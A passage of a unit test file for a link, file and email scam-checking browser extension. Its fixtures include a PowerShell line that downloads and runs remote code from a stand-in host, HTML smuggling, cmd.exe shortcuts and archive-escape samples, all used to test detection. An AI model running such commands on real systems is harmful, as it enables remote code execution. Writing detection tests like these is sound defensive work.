// Unit tests for the pure modules. Run: node --test tests/unit.test.mjs
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, readdirSync } from 'node:fs';
import { createRequire } from 'node:module';
import { crc32, deflateRawSync } from 'node:zlib';
import { stamped } from '../tools/stamp_site.mjs';

const require = createRequire(import.meta.url);
const file = (path) => new URL(`../extension/${path}`, import.meta.url);
const read = (path) => readFileSync(file(path), 'utf8');

// Minimal in-memory chrome.storage for shared/storage.js.
const store = {};
globalThis.chrome = {
  storage: { local: {
    async get(keys) { return structuredClone(Object.fromEntries([keys].flat().filter((k) => k in store).map((k) => [k, store[k]]))); },
    async set(values) { Object.assign(store, structuredClone(values)); },
    async remove(key) { delete store[key]; },
  } },
};
for (const name of ['heuristics', 'files', 'dangers', 'storage', 'search_lists', 'text_signals', 'wording_table', 'wording', 'email']) require(file(`shared/${name}.js`).pathname);
const { heuristics: H, files: F, storage: S, textSignals: T, searchLists, email: E } = globalThis.Nobite;

const score = (href, extra = {}) => H.analyzeLink({ href, rawHref: href, ...extra });
const ids = (result) => result.reasons.map((r) => r.id);

test('every entry of the safe test list gives the documented verdict', () => {
  for (const { check, href, text, level, reasons, tag } of JSON.parse(readFileSync(new URL('safe-links.json', import.meta.url)))) {
    const result = score(href, { text });
    assert.equal(result.level, level, `${check}: ${result.score} ${ids(result)}`);
    for (const id of reasons) assert.ok(ids(result).includes(id), `${check}: missing ${id}, got ${ids(result)}`);
    if (tag) assert.equal(result.tag, tag, check);
  }
});

test('docs: the test table and store summary match the code', () => {
  const doc = (name) => readFileSync(new URL(`../docs/${name}`, import.meta.url), 'utf8');
  const links = JSON.parse(readFileSync(new URL('safe-links.json', import.meta.url)));
  for (const { check, href, text, level } of links) {
    const row = `| ${check} | \`${text ? `[${text}](${href})` : href}\` | ${level[0].toUpperCase()}${level.slice(1)} |`;
    assert.ok(doc('TESTING.md').includes(row), `docs/TESTING.md should contain: ${row}`);
  }
  // The ready-made download has to be rebuilt with tools/package.mjs after a change.
  const zipped = readFileSync(new URL('../download/nobite.zip', import.meta.url));
  for (const name of ['background/service_worker.js', 'shared/files.js', 'shared/heuristics.js', 'popup/popup.js']) {
    const checksum = Buffer.alloc(4);
    checksum.writeUInt32LE(crc32(read(name)));
    assert.ok(zipped.includes(checksum), `download/nobite.zip has an old ${name}`);
  }
  const setup = readFileSync(new URL('../download/README.txt', import.meta.url));
  const checksum = Buffer.alloc(4);
  checksum.writeUInt32LE(crc32(setup));
  assert.ok(zipped.includes(checksum), 'download/nobite.zip has an old README.txt');
  assert.match(String(setup), /^[\x20-\x7e\r\n]+$/, 'plain letters, so every text editor shows it');
  // Google wants one more sentence than Microsoft allows. Otherwise the two policies are the same.
  const google = /\n\nNobite's use of information received through browser permissions follows the Chrome Web Store User Data Policy[^\n]*/;
  assert.match(doc('PRIVACY-CHROME.md'), google);
  assert.equal(doc('PRIVACY-CHROME.md').replace(google, ''), doc('PRIVACY.md'));
  assert.ok(doc('STORE.md').includes(JSON.parse(read('manifest.json').replace(/^\s*\/\/.*$/gm, '')).description));
});

test('ordinary addresses are not flagged', () => {
  const clean = `https://en.wikipedia.org/wiki/URL https://stackoverflow.com/q/1 https://meta.stackoverflow.com/ https://meta.wikimedia.org/
    https://roblox.fandom.com/wiki/A https://team.com https://stream.com https://steamdb.info/ https://discord.js.org/ https://discordjs.guide/
    https://www.bbc.co.uk/news https://www.amazon.co.jp/ https://www.google.com.br/ https://abc.xyz/ https://gitlab.com/ https://nodejs.org/en/download
    https://xn--mnchen-3ya.de/ https://xn--e1afmkfd.xn--p1ai/ https://login.microsoftonline.com/common/oauth2 http://192.168.1.1/setup.exe
    http://localhost:3000/a.zip https://github.com/torvalds/linux/archive/refs/heads/master.zip https://mail.web.de/ https://www.applebees.com/
    https://www.steamcleaning.com https://pineapple.com https://metamask.io https://www.epicgames.com/store https://goggles.com https://snapple.com
    https://accounts.google.com/signin?continue=https%3A%2F%2Fmail.google.com%2F https://s3.us-east-1.amazonaws.com/bucket/page.html
    https://news.ycombinator.com/item?id=1 https://docs.python.org/3/library/zipfile.html https://minecraft.net https://www.apple.com/shop`;
  for (const href of clean.split(/\s+/)) {
    const result = score(href);
    assert.equal(result.level, 'safe', `${href}: ${result.score} ${ids(result)}`);
  }
});

test('link text that names a file or library is not treated as an address', () => {
  for (const text of ['README.md', 'socket.io', 'ASP.NET', 'Node.js', 'v1.2.3', 'System.in', 'index.html', 'support@paypal.com', 'Read more at example.com today'])
    assert.equal(H.domainInText(text), null, text);
  assert.equal(H.domainInText('HTTPS://WWW.PayPal.com/x'), 'paypal.com');
  assert.equal(H.domainInText('paypal.com'), 'paypal.com');
  assert.equal(H.domainInText('discord.gg/abc'), 'discord.gg');
});

test('a brand cannot vouch for content that strangers publish on its hosts', () => {
  assert.equal(score('https://sites.google.com/view/x').tag, 'unknown');
  assert.equal(score('https://cdn.discordapp.com/attachments/1/2/x.exe').level, 'caution');
  assert.equal(score('https://ann.github.io/').tag, 'unknown');
  assert.equal(score('https://login.github.io/').level, 'caution', 'anyone can take such a name');
  assert.equal(score('https://google.xyz/').level, 'danger', 'only listed Google suffixes are official');
});

test('user lists: block, allow, most specific wins, unwrapped target counts', () => {
  const lists = { allow: ['paypa1.example', 'docs.blocked.example'], block: ['blocked.example'] };
  assert.equal(score('https://paypa1.example/', lists).tag, 'allowed');
  assert.equal(score('https://a.blocked.example/', lists).tag, 'blocked');
  assert.equal(score('https://docs.blocked.example/', lists).tag, 'allowed');
  assert.equal(score('https://www.google.com/url?q=https://blocked.example/', lists).tag, 'blocked');
  assert.equal(score('https://notblocked.example/', lists).tag, 'unknown');
  assert.equal(score('https://fine.example/', { ratings: { 'fine.example': 2 } }).level, 'caution');
  assert.equal(score('https://fine.example/', { ratings: { 'fine.example': 5 } }).level, 'safe');
});

test('same-site links skip host checks but not disguised downloads', () => {
  assert.equal(score('https://paypa1.example/next', { pageHost: 'www.paypa1.example' }).level, 'safe');
  assert.equal(score('https://x.example/a.pdf.exe', { pageHost: 'x.example' }).level, 'danger');
});

test("a platform's own shortener is not a warning on that platform", () => {
  assert.equal(score('https://t.co/abc', { pageHost: 'x.com', text: 'nytimes.com/story' }).level, 'safe');
  assert.equal(score('https://t.co/abc', { pageHost: 'forum.example' }).level, 'caution');
});

test('domain helpers', () => {
  assert.equal(H.registrableDomain('a.b.example.co.uk'), 'example.co.uk');
  assert.equal(H.registrableDomain('evil.github.io'), 'evil.github.io');
  assert.equal(H.registrableDomain('mail.web.de'), 'web.de');
  assert.equal(H.normalizeDomain(' https://WWW.Example.com/path '), 'example.com');
  assert.equal(H.normalizeDomain('*.münchen.de'), 'xn--mnchen-3ya.de');
  for (const bad of ['', 'two words', 'http://', 'javascript:alert(1)//', null, '__proto__']) assert.equal(H.normalizeDomain(bad), null, String(bad));
  assert.equal(H.toUnicodeHost('xn--80ak6aa92e.com'), 'аррӏе.com');
  assert.equal(H.toUnicodeHost('xn--fiqs8s.example'), '中国.example');
  assert.equal(H.toUnicodeHost('xn--\u0000'), 'xn--\u0000');
  assert.equal(H.editDistance('mircosoft', 'microsoft'), 1);
  assert.equal(H.defang('https://a.b.example/x.y'), 'hxxps://a[.]b[.]example/x.y');
});

test('pasted input: bare domain, Markdown and HTML links', () => {
  assert.deepEqual(H.parsePastedLink('paypal.com'), { href: 'https://paypal.com', text: '' });
  assert.deepEqual(H.parsePastedLink('[paypal.com](https://x.example/)'), { href: 'https://x.example/', text: 'paypal.com' });
  assert.deepEqual(H.parsePastedLink('<a class="b" href="https://x.example/?a=1&amp;b=2"><b>paypal.com</b></a>'), { href: 'https://x.example/?a=1&b=2', text: 'paypal.com' });
  assert.equal(score('javascript:alert(1)').level, 'danger');
  assert.equal(score('mailto:a@b.example').ok, false);
  assert.equal(score('not a url').ok, false);
});

test('typed nonsense gets no score, and unusual but real addresses still do', () => {
  const typed = (text) => score(H.parsePastedLink(text).href);
  for (const text of ['', ' ', 'asdf', 'hello world', 'hello%20world', 'not a link', '???', '...', '123', '1.5', '12:30', '1.2.3', '1.2.3.4.5', 'hello.World!', 'e.g.', 'a.b', 'localhost', 'https://asdf', 'http://', '/login', '[click](asdf)', '<a href="/login">x</a>', 'C:\\Users\\me', 'example.com, thanks']) assert.equal(typed(text).ok, false, text);
  for (const text of ['example.com', 'EXAMPLE.com', '//example.com/a', 'example.com:8080/x?y=1#z', 'münchen.de', 'xn--mnchen-3ya.de', 'пример.рф', 'a_b.example.com', 'example.com.', '192.168.1.1/admin', 'http://[::1]/', 'https://x.example/a b']) assert.equal(typed(text).ok, true, text);
  // The tricks the box is there for must not become “not an address”.
  assert.equal(typed('https://paypal.com@203.0.113.7/login').level, 'danger');
  for (const text of ['http://3405803783/login', 'http://0xCB007107/', '203.0.113.7/login', 'http://203.0.113.7:8080/']) assert.notEqual(typed(text).level, 'safe', text);
  assert.equal(typed('javascript:alert(1)').level, 'danger');
});

test('privacy rules: valid, unique, and in step with the code', () => {
  const rules = JSON.parse(read('rules/privacy_rules.json'));
  assert.equal(new Set(rules.map((r) => r.id)).size, rules.length);
  const strip = (rule) => rule.action.redirect.transform.queryTransform.removeParams;
  assert.deepEqual(strip(rules[0]), H.TRACKING_PARAMS);
  // Chrome applies only the top-priority redirect rule, even when it changes
  // nothing, so each site rule must repeat the whole general list.
  const siteRules = rules.filter((r) => r.action.type === 'redirect' && r.id !== 1);
  assert.ok(siteRules.length >= 5);
  for (const rule of siteRules) {
    assert.ok(rule.priority > rules[0].priority && rule.condition.requestDomains?.length, `rule ${rule.id}`);
    for (const name of H.TRACKING_PARAMS) assert.ok(strip(rule).includes(name), `rule ${rule.id} lacks ${name}`);
  }
  for (const rule of rules.filter((r) => r.action.type === 'block')) {
    assert.ok(rule.id >= 1000, `block rule ${rule.id} would be counted as a cleaned address`);
    assert.equal(rule.condition.domainType, 'thirdParty');
  }
});

test('manifest: every file exists, permissions are the documented minimum', () => {
  const manifest = JSON.parse(read('manifest.json').replace(/^\s*\/\/.*$/gm, ''));
  assert.deepEqual(manifest.permissions.toSorted(), ['alarms', 'declarativeNetRequestFeedback', 'declarativeNetRequestWithHostAccess', 'downloads', 'storage']);
  assert.equal(manifest.web_accessible_resources, undefined);
  assert.ok(manifest.description.length <= 132, 'the Web Store limit is 132 characters');
  const files = [manifest.background.service_worker, manifest.action.default_popup, ...Object.values(manifest.icons),
    ...manifest.content_scripts.flatMap((c) => [...c.js, ...(c.css ?? [])]), 'warning/warning.html', 'welcome/welcome.html', 'files/files.html', 'email/email.html'];
  for (const path of files) assert.ok(read(path).length, path);
});

test('no remote code, and only deep_scan.js talks to the network', () => {
  for (const dir of ['background', 'content', 'email', 'files', 'popup', 'shared', 'warning', 'welcome']) {
    for (const name of readdirSync(file(dir))) {
      const code = read(`${dir}/${name}`);
      assert.doesNotMatch(code, /\beval\(|new Function|innerHTML|insertAdjacentHTML|document\.write/, `${dir}/${name}`);
      assert.doesNotMatch(code, /<script[^>]+src="https?:/, `${dir}/${name}`);
      if (name !== 'deep_scan.js') assert.doesNotMatch(code.replace('fetch(chrome.runtime.getURL(', ''), /\bfetch\(|XMLHttpRequest|sendBeacon|WebSocket/, `${dir}/${name}`);
    }
  }
});

test('search lists: normalised, and the stylesheet covers every ad selector', () => {
  for (const domain of searchLists.CONTENT_FARMS) assert.equal(H.normalizeDomain(domain), domain);
  const css = read('content/search_cleaner.css');
  for (const engine of searchLists.ENGINES) assert.ok(css.split(engine.adBlocks).length >= 3, `${engine.name}: css needs hide and dim rules for ${engine.adBlocks}`);
  const google = searchLists.ENGINES.find((e) => e.id === 'google');
  assert.ok(google.host('www.google.co.uk', H));
  assert.ok(!google.host('www.google.evil.example', H));
});

test('storage: hostile or damaged input falls back to safe values', () => {
  const settings = S.cleanSettings({ paused: 'yes', ads: 'explode', shields: { links: false, extra: true }, __proto__: { polluted: 1 }, junk: 1 });
  assert.equal(settings.paused, false);
  assert.equal(settings.ads, 'dim');
  assert.deepEqual(settings.shields, { links: false, mail: true, files: true, privacy: true, search: true, trust: true });
  assert.ok(!('junk' in settings));
  assert.deepEqual(S.cleanLists({ allow: ['a.example', 'b.example', 5, 'bad domain'], block: ['B.example'] }), { allow: ['a.example'], block: ['b.example'], pausedSites: [] });
  const notes = S.cleanNotes(JSON.parse('{"__proto__":{"rating":5},"a.example":{"rating":9,"note":" hi "},"b.example":{}}'));
  assert.deepEqual(Object.keys(notes), ['a.example']);
  assert.equal(notes['a.example'].rating, 0);
  assert.equal({}.rating, undefined);
});

test('storage: allow and block exclude each other; backup round-trips without the key', async () => {
  await S.addToList('allow', 'https://www.one.example/x');
  await S.addToList('block', 'one.example');
  await S.addToList('block', 'two.example');
  await S.setNote('three.example', { rating: 4, note: 'Good shop' });
  await S.updateSettings((s) => { s.ads = 'hide'; });
  await S.setVirusTotalKey('a'.repeat(64));
  await assert.rejects(S.setVirusTotalKey('short'), /64 characters/);
  assert.deepEqual((await S.load()).lists, { allow: [], block: ['one.example', 'two.example'], pausedSites: [] });

  const backup = JSON.stringify(await S.exportBackup());
  assert.doesNotMatch(backup, /a{64}|virusTotal/);
  const snapshot = JSON.stringify(S.contentConfig(await S.load(), 'x.example'));
  assert.doesNotMatch(snapshot, /Good shop|a{64}/, 'pages must not receive notes or the key');

  for (const key of Object.keys(store)) delete store[key];
  await S.addToList('allow', 'two.example');
  assert.deepEqual(await S.importBackup(backup), { allow: 0, block: 2, pausedSites: 0, notes: 1 });
  const restored = await S.load();
  assert.deepEqual(restored.lists, { allow: [], block: ['one.example', 'two.example'], pausedSites: [] });
  assert.equal(restored.settings.ads, 'hide');
  assert.equal(restored.notes['three.example'].note, 'Good shop');
  await assert.rejects(S.importBackup('{}'), /not a Nobite backup/);
  await assert.rejects(S.importBackup('nope'), /not valid JSON/);
});

test('counters: concurrent updates are not lost, "today" resets on a new day', async () => {
  delete store.stats;
  await Promise.all(Array.from({ length: 20 }, () => S.addStats({ linksChecked: 1, bogus: 5, threatsWarned: -3 })));
  let stats = await S.getStats();
  assert.equal(stats.today.linksChecked, 20);
  assert.equal(stats.total.threatsWarned, 0);
  store.stats.day = '2000-01-01';
  stats = await S.getStats();
  assert.equal(stats.today.linksChecked, 0);
  assert.equal(stats.total.linksChecked, 20);
});

test('urgency wording', () => {
  const kinds = (text) => T.findUrgency(text).map((u) => u.id);
  assert.deepEqual(kinds('Only 1 left! 14 people viewing this right now'), ['scarcity', 'viewers']);
  assert.deepEqual(kinds('Hurry! Someone from Austin, Texas just bought this. 38 sold in the last 24 hours'), ['purchases', 'deadline']);
  assert.deepEqual(kinds('Offer ends in 10 minutes'), ['deadline']);
  assert.deepEqual(kinds('Only 3 of us went. The people looking at the painting left. Orders ship in 2 days.'), []);
});

test('scam wording needs the whole pattern, not one word', () => {
  const found = (text, options) => T.findScams(text, options).map((s) => s.id);
  assert.deepEqual(found('WARNING: your computer has been infected. Call Microsoft at 1-800-555-0100'), ['tech-support']);
  assert.deepEqual(found('My computer has been infected before. How do I clean it?'), []);
  assert.deepEqual(found('Send 0.5 BTC and get 1 BTC back'), ['crypto-doubling']);
  assert.deepEqual(found('You must pay the fee using Apple gift cards'), ['gift-card-payment']);
  assert.deepEqual(found('Enter your 12-word recovery phrase', { hasInput: true }), ['recovery-phrase']);
  assert.deepEqual(found('Enter your 12-word recovery phrase'), []);
});

test('countdown parsing', () => {
  assert.equal(T.parseRemaining('00:14:59'), 899);
  assert.equal(T.parseRemaining('02\nHours\n14\nMin\n33\nSec'), 8073);
  assert.equal(T.parseRemaining('14m59s'), 899);
  assert.equal(T.parseRemaining('Ends in 1d 2h 3m 4s'), 93784);
  assert.equal(T.parseRemaining('09 : 30'), 570);
  for (const other of ['10:30 am', 'Posted 5 minutes ago', '2024-01-01', '', 'x'.repeat(200)]) assert.equal(T.parseRemaining(other), null, other);
});

test('low-signal copy: repetition is flagged, normal prose is not', () => {
  const stuffed = 'Looking for the best cheap laptop? Our best cheap laptop list ranks every best cheap laptop so your best cheap laptop search ends here. '.repeat(14);
  assert.match(T.findLowSignalCopy(stuffed).detail, /best cheap laptop/);
  const prose = read('shared/heuristics.js').match(/\/\*\*[\s\S]*?\*\//g).join(' ').repeat(1) + read('background/deep_scan.js').match(/\/\*\*[\s\S]*?\*\//g).join(' ');
  assert.equal(T.findLowSignalCopy(prose), null);
  assert.equal(T.findLowSignalCopy('best cheap laptop '.repeat(20)), null, 'too short to judge');
});

test('pop-ups: marketing may be hidden; paywalls, logins, consent and checkout never', () => {
  const hide = (text, extra = {}) => T.isMarketingOverlay({ text, hasEmailField: true, ...extra });
  for (const text of ['Join our newsletter! Get 10% off your first order. By signing up you consent to receive emails.', 'Subscribe for updates and deals', 'Save 15% today with our mailing list'])
    assert.ok(hide(text), text);
  for (const text of [
    'Subscribe to continue reading this newsletter', 'You have 2 free articles left. Join our newsletter', 'Already a subscriber? Newsletter', 'Log in to get our newsletter',
    'Create a free account to read more. Get 10% off', 'Subscribe now for $4/month and get 50% off', 'We use cookies. Subscribe to our newsletter', 'Are you over 21? Join our mailing list',
    'Verify you are human newsletter', 'Your cart: get 10% off', 'Sign up to read full stories in our newsletter', 'Hello there', ''])
    assert.ok(!hide(text), text);
  assert.ok(!hide('Join our newsletter', { hasPasswordField: true }));
  assert.ok(!hide('Join our newsletter', { hasSensitiveField: true }));
  assert.ok(!hide('Join our newsletter', { hasEmailField: false }), 'one weak match without an email field is not enough');
});

// ───────────────────────── Files ─────────────────────────
// Every sample is built here from harmless bytes. None of them can run.

/** A ZIP from { name: text } or { name: { text, locked, full } }. */
function zip(files) {
  const parts = [], directory = [];
  let offset = 0;
  for (const [name, value] of Object.entries(files)) {
    const { text = '', locked = false, full } = typeof value === 'string' ? { text: value } : value;
    const data = Buffer.from(text), packed = deflateRawSync(data), title = Buffer.from(name);
    const common = Buffer.alloc(26);
    common.writeUInt16LE(20, 0); common.writeUInt16LE(locked ? 1 : 0, 2); common.writeUInt16LE(8, 4);
    common.writeUInt32LE(crc32(data), 10); common.writeUInt32LE(packed.length, 14); common.writeUInt32LE(full ?? data.length, 18); common.writeUInt16LE(title.length, 22);
    const tail = Buffer.alloc(14); tail.writeUInt32LE(offset, 10);
    parts.push(Buffer.from('PK\x03\x04'), common, title, packed);
    directory.push(Buffer.from('PK\x01\x02'), Buffer.from([20, 0]), common, tail, title);
    offset += 30 + title.length + packed.length;
  }
  const central = Buffer.concat(directory), end = Buffer.alloc(18);
  end.writeUInt16LE(Object.keys(files).length, 4); end.writeUInt16LE(Object.keys(files).length, 6);
  end.writeUInt32LE(central.length, 8); end.writeUInt32LE(offset, 12);
  return Buffer.concat([...parts, central, Buffer.from('PK\x05\x06'), end]);
}
/** The headers of a Windows program with nothing behind them. */
function programStub(signed) {
  const bytes = Buffer.alloc(1024);
  bytes.write('MZ'); bytes.writeUInt32LE(128, 60); bytes.write('PE\0\0', 128, 'latin1');
  bytes.writeUInt16LE(0x20b, 152);
  if (signed) { bytes.writeUInt32LE(900, 152 + 112 + 32); bytes.writeUInt32LE(100, 152 + 112 + 36); }
  return bytes;
}
const utf16 = (text) => Buffer.from(text, 'utf16le');
const OLE = Buffer.from('d0cf11e0a1b11ae1', 'hex');
const check = (name, content, options) => F.checkFile(new Blob([content]), { name, ...options });
const expect = async (name, content, level, ...wanted) => {
  const result = await check(name, content);
  assert.equal(result.level, level, `${name}: ${result.score} ${ids(result)}`);
  for (const id of wanted) assert.ok(ids(result).includes(id), `${name}: missing ${id}, got ${ids(result)}`);
  return result;
};
const OFFICE = { '[Content_Types].xml': '<Types/>', 'word/document.xml': '<w:document/>' };

test('files: ordinary files show no warning signs', async () => {
  await expect('letter.pdf', '%PDF-1.7\n1 0 obj << /Type /Catalog >>', 'safe');
  await expect('photo.jpg', Buffer.from('ffd8ffe000104a464946', 'hex'), 'safe');
  await expect('photo.jpg', Buffer.concat([Buffer.from('RIFF\0\0\0\0WEBPVP8 ', 'latin1')]), 'safe');
  await expect('notes.txt', 'Buy milk', 'safe');
  await expect('essay.docx', zip(OFFICE), 'safe');
  await expect('old.doc', Buffer.concat([OLE, Buffer.alloc(600)]), 'safe');
  await expect('photos.zip', zip({ 'a.jpg': 'x', 'b/c.png': 'y' }), 'safe');
  await expect('song.mp3', Buffer.from('ID3\x04\0\0', 'latin1'), 'safe');
  await expect('drawing.svg', '<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"><path d="M0 0"/></svg>', 'safe');
  await expect('empty.txt', '', 'safe');
  await expect('README', 'Hello', 'safe');
  assert.equal((await check('letter.pdf', '%PDF-1.7')).label, 'No warning signs', 'never called safe');
});

test('files: names that hide what a file is', async () => {
  await expect('invoice.pdf.exe', programStub(true), 'danger', 'name-decoy');
  await expect('photo\u202Egpj.exe', programStub(true), 'danger', 'name-flipped');
  await expect(`statement${' '.repeat(40)}.scr`, programStub(true), 'danger', 'name-padded');
  assert.equal(F.checkDownload({ name: 'C:\\Users\\x\\Downloads\\invoice.pdf.exe' }).level, 'danger');
  assert.equal(F.checkDownload({ name: '/home/x/jquery.min.js' }).level, 'caution');
  assert.equal(F.checkDownload({ name: 'holiday.photos.zip' }).level, 'caution');
  assert.equal(F.checkDownload({ name: 'report.v2.pdf' }).level, 'safe');
});

test('files: the contents decide, whatever the name says', async () => {
  await expect('invoice.pdf', programStub(true), 'danger', 'mismatch');
  await expect('photos.zip', programStub(true), 'danger', 'mismatch');
  await expect('data.bin', programStub(true), 'caution', 'type');
  await expect('letter.pdf', '<!DOCTYPE html><title>404</title>', 'caution', 'mismatch');
  await expect('game', Buffer.from('\x7fELF\x02\x01', 'latin1'), 'caution', 'type');
});

test('files: programs, signatures and scripts', async () => {
  const signed = await expect('setup.exe', programStub(true), 'caution', 'type');
  assert.ok(!ids(signed).includes('unsigned'));
  assert.match(signed.notes.join(), /did not verify/);
  await expect('setup.exe', programStub(false), 'caution', 'unsigned');
  await expect('clean.bat', '@echo off\r\ndir', 'caution', 'type');
  await expect('update.ps1', "iex (New-Object Net.WebClient).DownloadString('https://x.example')", 'danger', 'script-fetch');
  await expect('Invoice.lnk', Buffer.concat([Buffer.from('4c0000000114020000000000', 'hex'), utf16('C:\\Windows\\System32\\cmd.exe')]), 'danger', 'shortcut-tool');
});

test('files: documents', async () => {
  await expect('form.docm', zip({ ...OFFICE, 'word/vbaProject.bin': 'x' }), 'caution', 'macros');
  assert.equal(F.checkDownload({ name: 'form.docm' }).level, 'caution');
  assert.equal(F.checkDownload({ name: 'form.docx' }).level, 'safe');
  await expect('sheet.xls', Buffer.concat([OLE, utf16('_VBA_PROJECT')]), 'caution', 'macros');
  await expect('locked.docx', Buffer.concat([OLE, utf16('EncryptedPackage')]), 'safe', 'locked');
  await expect('cv.docx', zip({ ...OFFICE, 'word/_rels/settings.xml.rels': '<Relationship Type="http://x/attachedTemplate" Target="https://x.example/t.dotm" TargetMode="External"/>' }), 'danger', 'remote-template');
  await expect('order.pdf', '%PDF-1.4 << /S /Launch /F (cmd) >>', 'caution', 'pdf-launch');
  await expect('order.pdf', '%PDF-1.4 << /S /JavaScript >>', 'safe', 'pdf-script');
  await expect('bank.html', '<html><form action="https://x.example"><input type="password">', 'danger', 'html-login');
  await expect('voicemail.html', '<html><script>const b = new Blob([atob("eA==")]); URL.createObjectURL(b)</script>', 'danger', 'html-smuggle');
  await expect('logo.svg', '<svg xmlns="http://www.w3.org/2000/svg" onload="x()"></svg>', 'danger', 'svg-code');
});

test('files: archives are listed without unpacking', async () => {
  await expect('tool.zip', zip({ 'tool/tool.exe': 'x', 'tool/readme.txt': 'y' }), 'caution', 'zip-program');
  await expect('photos.zip', zip({ 'IMG_001.jpg.exe': 'x' }), 'danger', 'zip-disguise');
  await expect('invoice.zip', zip({ 'invoice.js.vbs': { text: 'x', locked: true } }), 'danger', 'zip-program', 'zip-locked');
  await expect('x.zip', zip({ '../../Startup/a.txt': 'x' }), 'danger', 'zip-escape');
  await expect('x.zip', zip({ 'a.txt': { text: 'x', full: 4_000_000_000 } }), 'danger', 'zip-bomb');
  await expect('x.zip', zip({ 'inner.zip': 'x' }), 'safe', 'zip-nested');
  await expect('x.zip', Buffer.from('PK\x03\x04 and then nothing useful'), 'caution', 'unreadable');
  await expect('x.zip', Buffer.concat([Buffer.from('PK\x03\x04'), Buffer.from('PK\x05\x06'), Buffer.alloc(18, 0xff)]), 'caution', 'unreadable');
  await expect('x.rar', Buffer.from('Rar!\x1a\x07\x01\0', 'latin1'), 'caution', 'type');
});

test('files: where a download came from counts', () => {
  const from = (url, lists) => F.checkDownload({ name: 'notes.txt', size: 1, url, ...lists });
  assert.equal(from('https://files.example/notes.txt').level, 'safe');
  assert.deepEqual(ids(from('https://paypa1.example/notes.txt')), ['source']);
  assert.equal(from('https://paypa1.example/notes.txt').level, 'danger');
  assert.equal(from('https://bad.example/notes.txt', { block: ['bad.example'] }).level, 'danger');
  const trusted = { url: 'https://good.example/a', allow: ['good.example'] };
  assert.equal(F.checkDownload({ name: 'setup.exe', ...trusted }).level, 'safe', 'allowed sites may send programs');
  assert.equal(F.checkDownload({ name: 'cv.pdf.exe', ...trusted }).level, 'danger', 'but not disguised ones');
  assert.equal(F.checkDownload({ name: 'a.txt', url: 'blob:https://x.example/1' }).source, '');
});

test('files: fingerprint, sizes and damaged input', async () => {
  assert.equal(await F.fingerprint(new Blob(['abc'])), 'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad');
  assert.deepEqual([0, 1, 1023, 1024, 1536, 1048576, 5e9].map(F.sizeText), ['0 bytes', '1 byte', '1023 bytes', '1 KB', '1.5 KB', '1 MB', '4.7 GB']);
  // Cut and scrambled files must give a verdict, never an exception.
  const samples = [zip({ ...OFFICE, 'word/vbaProject.bin': 'x', 'word/_rels/document.xml.rels': 'x'.repeat(500) }), programStub(true), Buffer.concat([OLE, utf16('_VBA_PROJECT')])];
  let seed = 7;
  const random = (n) => (seed = (seed * 48271) % 2147483647) % n;
  for (let i = 0; i < 400; i++) {
    const bytes = Buffer.from(samples[i % samples.length]);
    for (let j = 0; j < 6; j++) bytes[random(bytes.length)] = random(256);
    const result = await check(['a.docx', 'a.zip', 'a.exe', 'a'][i % 4], bytes.subarray(0, random(bytes.length) + 1));
    assert.ok(result.ok && result.score >= 0 && result.score <= 100);
  }
});

// ───────────────────────── Emails ─────────────────────────
// All made up: .example cannot be registered, and 203.0.113.7 belongs to no one.

const NO_LISTS = { allow: [], block: [], ratings: {} };
const eml = (headers, body) => new Blob([Object.entries(headers).map(([name, value]) => `${name}: ${value}`).join('\r\n') + '\r\n\r\n' + body]);
const page = (headers, body) => eml({ ...headers, 'MIME-Version': '1.0', 'Content-Type': 'text/html; charset=utf-8' }, body);
const proven = (domain) => ({ 'Authentication-Results': `mx.google.com;\r\n dkim=pass header.i=@${domain};\r\n dmarc=pass (p=REJECT) header.from=${domain}` });
const paste = (text, sender = '', html = []) => E.checkPasted({ text, html, sender }, NO_LISTS);
const mailIs = async (name, checking, level, ...wanted) => {
  const result = await checking;
  assert.ok(result.ok, `${name}: ${result.error}`);
  assert.equal(result.level, level, `${name}: ${result.score} ${ids(result)}`);
  for (const id of wanted) assert.ok(ids(result).includes(id), `${name}: missing ${id}, got ${ids(result)}`);
  return result;
};
const saved = (blob, lists = NO_LISTS) => E.checkEmailFile(blob, lists);

test('emails: common scams are recognised', async () => {
  await mailIs('free mailbox', saved(page({ From: '"PayPal Support" <desk88@gmail.com>', Subject: 'Your account has been limited' }, '<p>Dear customer, <a href="https://accounts-check.example/">verify your account</a> within 24 hours.</p>')), 'danger', 'sender-brand', 'mail-threat', 'mail-deadline');
  await mailIs('look-alike sender', saved(page({ From: 'Billing <service@paypa1.example>', Subject: 'Receipt' }, '<p>Thank you.</p>')), 'danger', 'sender-domain');
  await mailIs('another address as the name', saved(page({ From: '"service@paypal.com" <x@mailer.example>', Subject: 'Receipt' }, '<p>Thank you.</p>')), 'danger', 'sender-decoy');
  await mailIs('foreign letters', saved(page({ From: `=?utf-8?B?${Buffer.from('РауРаl Support').toString('base64')}?= <x@mailer.example>`, Subject: 'Hi' }, '<p>Thank you.</p>')), 'danger', 'sender-letters');
  await mailIs('link text lies', saved(page({ From: 'Ann <ann@friend.example>', Subject: 'Look' }, '<a href="http://203.0.113.7/x">https://www.paypal.com/</a>')), 'danger', 'mail-link');
  await mailIs('password field', saved(page({ From: 'IT <it@company.example>', Subject: 'Sign in' }, '<form action="https://plain.example/a"><input name=p type=password></form>')), 'danger', 'mail-form');
  await mailIs('blackmail', paste('I hacked your device and recorded you through your webcam. Send $900 in Bitcoin within 48 hours or I will send the video to all your contacts.'), 'danger', 'mail-blackmail');
  await mailIs('gift cards', paste('I am in a meeting and need you to buy 5 gift cards. Scratch the back and send me the codes.', 'Anna Smith <office@outlook.com>'), 'danger', 'mail-gift-cards');
  await mailIs('wallet', paste('To keep your wallet active, please enter your 12-word recovery phrase on the page below: https://wallet-sync.example/'), 'danger', 'mail-wallet');
  await mailIs('fortune', paste('I am barrister John. My late client left an inheritance of $10.5 million. Reply with your full name so we can transfer the money.'), 'danger', 'mail-fortune', 'mail-reads');
  await mailIs('bank change', paste('Please note that our bank details have changed. Please pay the invoice into the new account below. Kind regards', 'Accounts <accounts@supplier.example>'), 'caution', 'mail-bank-change');
  await mailIs('fake bill', paste('Your subscription renewed for $399.99. If you did not authorize this payment, call us at +1 (800) 555-0199 to cancel.', 'PayPal <service@paypal.com>'), 'caution', 'mail-callback');
  await mailIs('mailbox full', paste('Your mailbox is full and 14 messages are held. Click below to keep the same password: https://upgrade.example/'), 'caution', 'mail-mailbox');
